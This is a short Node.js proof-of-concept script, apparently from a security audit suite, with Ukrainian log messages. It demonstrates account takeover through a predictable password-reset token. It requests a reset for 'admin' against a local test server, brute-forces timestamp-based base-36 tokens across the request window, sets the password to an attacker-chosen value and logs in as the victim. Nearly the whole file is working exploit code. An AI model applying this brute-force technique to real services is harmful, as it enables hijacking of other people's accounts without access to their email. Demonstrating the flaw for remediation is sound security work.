'use strict';

const { startServer, call, logReq, logRes, hr } = require('./_helper');

(async () => {
  const { server, base } = await startServer();
  hr('PoC V4 - передбачуваний токен скидання пароля, CWE-330 / CWE-338');

  const victim = 'admin';

  const tBefore = Date.now();
  logReq('POST', '/api/password-reset/request', { body: { username: victim } });
  const req = await call(base, 'POST', '/api/password-reset/request', { body: { username: victim } });
  logRes(req);
  const tAfter = Date.now();

  console.log(`Відоме вікно часу запиту: [${tBefore}, ${tAfter}] (${tAfter - tBefore} мс)`);
  console.log('Перебір кандидатів: для кожного ms у вікні × домішка 0..999 формуємо токен');
  console.log('і намагаємося скинути пароль жертви на відомий нам новий пароль.');
  console.log('');

  const NEW_PASSWORD = 'pwned-by-attacker';
  let tries = 0;
  let success = null;
  for (let ms = tBefore; ms <= tAfter && !success; ms++) {
    for (let r = 0; r < 1000; r++) {
      const candidate = (ms * 1000 + r).toString(36);
      tries++;
      const res = await call(base, 'POST', '/api/password-reset/confirm', {
        body: { token: candidate, newPassword: NEW_PASSWORD },
      });
      if (res.status === 200) { success = { candidate, tries }; break; }
    }
  }

  if (success) {
    console.log(`[ЗАХОПЛЕНО] Дійсний токен відновлено: "${success.candidate}" за ${success.tries} спроб.`);

    const relog = await call(base, 'POST', '/api/login', { body: { username: victim, password: NEW_PASSWORD } });
    console.log(`Вхід як ${victim} з паролем зловмисника: HTTP ${relog.status} (токен видано: ${!!relog.data.token})`);
  } else {
    console.log('Токен не відновлено в межах вікна.');
  }
  console.log('');
  console.log('ВИСНОВОК: простір токена мізерний (вікно_мс × 1000); повне захоплення');
  console.log('облікового запису без доступу до листа жертви.');

  server.close();
})();
